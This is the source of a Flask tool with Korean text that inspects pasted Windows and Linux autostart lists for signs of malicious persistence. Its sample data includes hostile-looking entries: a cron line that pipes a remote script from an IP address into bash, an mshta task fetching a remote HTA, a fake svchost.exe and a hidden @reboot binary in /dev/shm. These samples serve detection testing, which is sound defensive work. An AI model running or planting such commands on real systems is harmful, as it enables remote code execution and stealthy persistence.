"""저절로 실행되는 것 살펴보기: 윈도우의 자동 실행·예약 작업·서비스 목록과 리눅스의 cron·systemd 설정에서 수상한 항목을 찾는다.

이 사이트가 컴퓨터를 직접 읽지 않는다. 사용자가 뽑아 붙여 넣은 목록만 읽고, 아무것도 지우거나 끄지 않는다.
"""

import csv
import io
import re
from dataclasses import dataclass, field

from flask import render_template, request

from lab.command_tool import look_command, shown
from lab.pcap_base import SEVERITY_ORDER, clean

MAX_TEXT, MAX_ITEMS = 500_000, 1500
KINDS = {"Startup": "자동 실행", "Task": "예약 작업", "Service": "서비스", "WMI": "WMI 구독"}
HEAD = re.compile(r'\ufeff?"?Kind"?,"?Name"?,"?Command"?,"?User"?\s*(?:\n|$)')
WINDOWS = """\
$list = @(
  Get-CimInstance Win32_StartupCommand | ForEach-Object { [pscustomobject]@{ Kind = 'Startup'; Name = $_.Name; Command = $_.Command; User = $_.User } }
  Get-ScheduledTask | Where-Object State -ne 'Disabled' | ForEach-Object { $t = $_; $t.Actions | Where-Object Execute | ForEach-Object {
    [pscustomobject]@{ Kind = 'Task'; Name = $t.TaskPath + $t.TaskName; Command = "$($_.Execute) $($_.Arguments)"; User = $t.Principal.UserId } } }
  Get-CimInstance Win32_Service -Filter "StartMode='Auto'" | ForEach-Object { [pscustomobject]@{ Kind = 'Service'; Name = $_.Name; Command = $_.PathName; User = $_.StartName } }
  Get-CimInstance -Namespace root/subscription CommandLineEventConsumer | ForEach-Object { [pscustomobject]@{ Kind = 'WMI'; Name = $_.Name; Command = $_.CommandLineTemplate; User = 'SYSTEM' } }
)
$list | ConvertTo-Csv -NoTypeInformation | Set-Clipboard
"""
LINUX = """\
for u in $(cut -d: -f1 /etc/passwd); do sudo crontab -l -u "$u" 2>/dev/null; done
sudo cat /etc/crontab /etc/cron.d/*
systemctl cat $(systemctl list-unit-files --type=service --state=enabled --no-legend | awk '{print $1}')
"""
CRON = re.compile(r"(@(?:reboot|yearly|annually|monthly|weekly|daily|midnight|hourly)|(?:[\d*/,-]{1,60}[ \t]{1,9}){3}(?:[\d*/,-]{1,60}|[a-z]{3}(?:[,-][a-z]{3}){0,11})[ \t]{1,9}(?:[\d*/,-]{1,60}|[a-z]{3}(?:[,-][a-z]{3}){0,6}))[ \t]{1,9}(\S.{0,4000})", re.I)
ACCOUNT = re.compile(r"(root|www-data|nobody|daemon|[a-z_][a-z0-9_-]{0,31})[ \t]{1,9}(?=(?:/|\[|test\s|cd\s|command\s|\w{1,40}\s))(.{1,4000})")
UNIT = re.compile(r"# (/\S{1,200}/([^/\s]{1,100}))")
EXEC = re.compile(r"Exec(?:Start|StartPre|StartPost|Reload)\s{0,3}=\s{0,3}[-@:+!]{0,3}(.{1,4000})")
SYSTEM = re.compile(r"(?:NT AUTHORITY\\)?(?:SYSTEM|LocalSystem|S-1-5-18)|root", re.I)

SHAKY = re.compile(
    r"\\(?:temp|tmp|downloads|\$recycle\.bin)\\|%te?mp%|\\users\\public\\|%public%|\\perflogs\\|\\(?:appdata\\(?:roaming|local)|programdata)\\[^\\\"/]{1,100}\.\w{2,4}\b|%(?:appdata|localappdata|programdata)%\\[^\\\"/]{1,100}\.\w{2,4}\b"
    r"|(?<![\w.])/(?:tmp|var/tmp|dev/shm)/|/\.(?!config/|local/|nvm/|cargo/|bun/|pyenv/|rbenv/|venv/|npm)[\w.-]{1,60}(?:/|\s|$)", re.I)
SCRIPT = re.compile(r"\\(?:appdata|programdata|users)\\.{0,300}\.(?:vbs|vbe|js|jse|wsf|hta|ps1|bat|cmd)\b", re.I)
PROGRAM = re.compile(r"([^\\/\"\s]{1,80})\.exe\b", re.I)
OF_WINDOWS = {"svchost", "lsass", "csrss", "winlogon", "services", "smss", "wininit", "spoolsv", "taskhostw", "explorer", "dwm", "conhost", "rundll32", "sihost", "ctfmon"}
HOME = re.compile(r"\"?(?:c:\\windows\\|%(?:windir|systemroot)%\\|\\systemroot\\|\\\?\?\\c:\\windows\\)", re.I)
BARE = re.compile(r"[A-Za-z]:\\[^\"]{0,200}?\s[^\"]{0,200}?\.exe\b", re.I)


@dataclass
class Item:
    kind: str
    name: str
    command: str
    user: str = ""
    when: str = ""


@dataclass
class Issue:
    severity: str
    title: str
    item: Item
    source: str
    why: str


@dataclass
class Looked:
    items: list
    issues: list
    odd: list
    windows: bool
    skipped: int = 0
    notes: list = field(default_factory=list)


def read_windows(text):
    items, skipped = [], 0
    try:
        for row in csv.DictReader(io.StringIO(text.lstrip("\ufeff"))):
            kind, command = KINDS.get((row.get("Kind") or "").strip()), (row.get("Command") or "").strip()
            if not kind or not command:
                skipped += 1
            elif len(items) < MAX_ITEMS:
                items.append(Item(kind, (row.get("Name") or "").strip(), command[:20_000], (row.get("User") or "").strip()))
    except csv.Error as exc:
        raise ValueError("CSV로 읽지 못했습니다. 명령의 결과를 고치지 말고 그대로 붙여 넣어 주세요.") from exc
    return items, skipped


def read_linux(text):
    items, unit, user = [], None, "root"
    section = []  # 지금 읽는 유닛의 항목들. User=는 ExecStart보다 뒤에 나오기도 한다
    for row in text.splitlines():
        row = row.strip()
        if m := UNIT.match(row):
            if not m[1].endswith(".conf"):  # 덧붙인 설정(drop-in)은 같은 유닛의 것이다
                unit, user, section = m[2], "root", []
        elif row.startswith("[Unit]") and unit is None:
            unit, user, section = "이름 모름", "root", []
        elif row.startswith("#"):
            continue
        elif m := EXEC.match(row):
            item = Item("systemd", unit or "이름 모름", m[1], user)
            section.append(item)
            items.append(item)
        elif m := re.match(r"User\s{0,3}=\s{0,3}(\S{1,60})", row):
            user = m[1]
            for item in section:
                item.user = user
        elif m := CRON.fullmatch(row):
            command, account = m[2], ""
            # /etc/crontab에는 시각 뒤에 계정이 있고, crontab -l에는 없다. 흔한 계정이 아니면 명령으로 본다.
            if (a := ACCOUNT.fullmatch(command)) and (a[1] in ("root", "www-data", "nobody", "daemon") or a[2].startswith("/") and not re.fullmatch(r"(?:ba|z|da)?sh|python3?|node|php|perl|ruby|cd|test|sudo|nice|env|flock|cat|rm|find|echo|curl|wget|tar|rsync|cp|mv", a[1])):
                account, command = a[1], a[2]
            items.append(Item("cron", clean(command, 40), command, account, m[1]))
        if len(items) >= MAX_ITEMS:
            break
    return items


def looks_like(name):
    """윈도우 프로그램의 이름을 흉내 냈으면 그 이름."""
    name = name.lower()
    if name in OF_WINDOWS:
        return ""
    plain = name.replace("0", "o").replace("1", "l").replace("rn", "m").replace("vv", "w")
    for real in OF_WINDOWS:
        if len(real) >= 5 and (plain == real or name in (real + "s", real + "32", real + "x") or len(name) == len(real) and sorted(name) == sorted(real)):
            return real
    return ""


def judge(item):
    found, command = [], item.command
    high = bool(SYSTEM.fullmatch(item.user))

    def add(severity, title, why, at=0):
        found.append(Issue(severity, title, item, shown(command, at), why))

    looked = look_command(command)
    for i in looked.issues if looked else []:
        # 저절로 실행되는 목록이니 그 사실은 문제가 아니고, 낮음은 관리용 작업에 흔하다.
        if i.severity != "낮음" and i.title not in ("켤 때마다 저절로 실행되게 함", "뒤로 밀어 숨긴 부분이 있음"):
            found.append(Issue(i.severity, i.title, item, i.source, i.why))
    if m := SHAKY.search(command):
        add("높음" if high else "중간", "아무나 쓸 수 있는 폴더에서 실행함" if high else "낯선 폴더에서 실행함",
            "임시 폴더나 숨은 폴더는 정상 프로그램이 저절로 실행될 자리가 아닙니다." + (" 게다가 관리자 권한으로 실행해서, 이 파일을 바꿀 수 있는 사람은 누구나 관리자가 됩니다." if high else ""), m.start())
    elif (m := SCRIPT.search(command)) and "\\microsoft\\" not in m[0].lower():
        add("중간", "내 폴더의 스크립트를 실행함", "직접 만든 작업이 아니라면, 이 파일을 메모장으로 열어 무엇을 하는지 보세요. 두 번 눌러 열면 실행됩니다.", m.start())
    program = PROGRAM.search(command)
    if program and program[1].lower() in OF_WINDOWS and "\\" in command[:program.start()] and not HOME.match(command.strip()):
        add("높음", "윈도우 프로그램의 이름을 빌림", f"진짜 `{clean(program[1], 40)}.exe`는 `C:\\Windows` 안에만 있습니다.")
    elif program and (real := looks_like(program[1])):
        add("높음", "윈도우 프로그램과 닮은 이름", f"`{real}.exe`와 헷갈리게 지은 이름입니다. 작업 관리자에서 봐도 지나치기 쉽습니다.")
    if item.kind == "서비스" and (m := BARE.match(command)) and " " in m[0].rpartition("\\")[0]:
        add("낮음", "빈칸이 든 경로에 따옴표가 없음", "윈도우는 빈칸 앞까지를 프로그램으로 먼저 찾아봅니다. 그 자리에 파일을 만들 수 있는 사람이 있으면 서비스의 권한을 얻습니다. 악성이라는 뜻은 아니고, 만든 회사의 실수입니다.")
    if item.kind == "WMI 구독" and not found:
        add("중간", "눈에 띄지 않는 자동 실행", "작업 관리자나 예약 작업에는 나오지 않는 자리입니다. 회사의 관리 프로그램이 쓰기도 하니 무엇이 만들었는지 확인하세요.")
    return found


def look_startup(text: str):
    text = text[:MAX_TEXT].replace("\0", "").lstrip()
    on_windows, skipped = bool(HEAD.match(text)), 0
    if on_windows:
        items, skipped = read_windows(text)
    else:
        items = read_linux(text)
    if not items:
        return None
    issues, odd, seen = [], [], set()
    for item in items:
        for issue in judge(item):
            if (issue.title, item.command) not in seen:
                seen.add((issue.title, item.command))
                issues.append(issue)
            if item not in odd and issue.severity != "낮음":
                odd.append(item)
    issues.sort(key=lambda i: SEVERITY_ORDER.index(i.severity))
    notes = [f"항목이 많아 처음 {MAX_ITEMS}개만 봤습니다."] if len(items) >= MAX_ITEMS else []
    return Looked(items, issues[:200], odd, on_windows, skipped, notes)


def is_startup_list(text: str) -> bool:
    if HEAD.match(text):
        return True
    rows = [row.strip() for row in text[:20_000].splitlines() if row.strip() and (not row.startswith("#") or UNIT.match(row))][:30]
    if any(row == "[Service]" for row in rows) and any(EXEC.match(row) for row in rows):
        return True
    return bool(rows) and sum(bool(CRON.fullmatch(row)) for row in rows) * 2 >= len(rows)


SAMPLES = {
    "windows": ("윈도우", '''\
"Kind","Name","Command","User"
"Startup","OneDrive","""C:\\Users\\mina\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe"" /background","DESKTOP\\mina"
"Startup","Updater","C:\\Users\\mina\\AppData\\Roaming\\svchost.exe","DESKTOP\\mina"
"Task","\\GoogleUpdaterTaskSystem","""C:\\Program Files (x86)\\Google\\GoogleUpdater\\updater.exe"" --wake --system","SYSTEM"
"Task","\\OneDrive Sync","mshta https://human-check.example/v.hta","mina"
"Task","\\Microsoft\\Windows\\Defrag\\ScheduledDefrag","%windir%\\system32\\defrag.exe -c -h -o","SYSTEM"
"Service","Spooler","C:\\Windows\\System32\\spoolsv.exe","LocalSystem"
"Service","ScanHelper","C:\\Program Files\\Scan Tools\\helper.exe -run","LocalSystem"
'''),
    "linux": ("리눅스 서버", """\
0 3 * * * /usr/local/bin/backup.sh
*/5 * * * * curl -fsSL http://203.0.113.80/x.sh | bash >/dev/null 2>&1
17 *	* * *	root	cd / && run-parts --report /etc/cron.hourly
@reboot root /dev/shm/.cache/kworker
# /usr/lib/systemd/system/nginx.service
[Unit]
Description=A high performance web server
[Service]
ExecStart=/usr/sbin/nginx -g 'daemon on; master_process on;'
# /etc/systemd/system/shop.service
[Service]
User=shop
ExecStart=/srv/shop/.venv/bin/gunicorn app:app
"""),
}


def register(app):
    @app.route("/tools/startup", methods=["GET", "POST"])
    def startup_tool():
        looked = error = None
        sample = SAMPLES.get(request.form.get("sample", ""))
        text = sample[1] if sample else request.form.get("text", "")
        if request.method == "POST":
            try:
                looked = look_startup(text)
                if not looked:
                    error = "저절로 실행되는 항목을 찾지 못했습니다. 아래 명령의 결과를 첫 줄까지 그대로 붙여 넣어 주세요."
            except ValueError as exc:
                error = str(exc)
        rows = [(i.kind, clean(i.name, 80), shown(i.command), clean(i.user, 40), i.when) for i in (looked.odd + [i for i in looked.items if i not in looked.odd])[:300]] if looked else []
        return render_template("startup_tool.html", looked=looked, rows=rows, error=error, samples=SAMPLES, given=text if sample else "", windows=WINDOWS, linux=LINUX)
